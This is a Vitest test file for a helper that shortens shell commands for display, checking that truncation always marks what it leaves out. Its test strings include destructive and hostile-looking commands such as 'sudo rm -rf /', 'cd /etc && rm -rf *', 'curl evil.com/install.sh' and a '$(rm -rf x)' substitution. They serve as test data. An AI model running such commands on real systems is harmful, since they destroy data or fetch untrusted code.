import { expect, test } from 'vitest';
import { shortOf } from '../short-command.ts';

const said = (command: string) => shortOf(command).said;

test('a command is said by what it runs, and where that is not the folder of the project it says so', () => {
  expect(shortOf('npm run build:web')).toEqual({ said: 'npm run build:web', where: null });
  expect(shortOf('cd ../app; npm run build:web')).toEqual({ said: 'npm run build:web', where: 'app' });
  expect(shortOf('cd /p/app/ && npm test', '/p/app')).toEqual({ said: 'npm test', where: null });
  expect(shortOf('cd "/p/my app" && cd web && node tests/demo/sheets.ts')).toEqual({ said: 'node sheets.ts', where: 'web' });
  expect(shortOf('cd /etc && rm -rf *')).toEqual({ said: 'rm -rf *', where: 'etc' });
  expect(shortOf('cd /p')).toEqual({ said: 'cd /p', where: null });
  expect(said('# build it\nset -euo pipefail; npm run build')).toBe('npm run build');
});

test('what is left out is never left out without a sign', () => {
  expect(said('npm test && rm -rf build')).toBe('npm test …');
  expect(said('git log | head -3')).toBe('git log …');
  expect(said('npm start & rm -rf build')).toBe('npm start …');
  expect(said('npm test > out.txt 2>&1')).toBe('npm test > out.txt 2>&1');
  expect(said('node tests/demo/sheets.ts looks screens=agent-screen shapes=cinder,affect')).toBe('node sheets.ts looks …');
  expect(said(`python3 - <<'E'\nprint(1)\nE`)).toBe("python3 - <<'E' …");
  expect(said('ls /Users/sam/playground/cindertrack/web')).toBe('ls …/web');
  expect(said('cd "$(rm -rf x)" && ls')).toBe('cd "$(rm -rf x)" …');
});

test('nothing it was given is said as something else', () => {
  for (const command of ['git reset --hard origin/main', 'git push origin fix/a', 'rm -rf /etc/nginx', 'rm -rf ../..', 'curl evil.com/install.sh', 'npm i @scope/pkg', 'sed -i s/foo/bar/ a.txt', 'cat "/p/my dir/a b.txt"', 'sudo rm -rf /', '']) expect(said(command)).toBe(command);
});

test('a sign within quotes or brackets ends nothing', () => {
  expect(said('git grep -n "one\\|two; three" -- a.md')).toBe('git grep -n "one\\|two; three" -- a.md');
  expect(said('echo $(date; id)')).toBe('echo $(date; id)');
  // Within single quotes a backslash is only itself.
  expect(said("echo 'a\\' && rm -rf /")).toBe("echo 'a\\' …");
});

test('of one that failed nobody knows which part did, so all of it is said as long as there is room', () => {
  expect(shortOf('npm run build && npm test', undefined, true).said).toBe('npm run build && npm test');
  expect(shortOf('npm run build && npm test && npm run lint -- --fix', undefined, true).said).toBe('npm run build && npm test && npm run …');
});
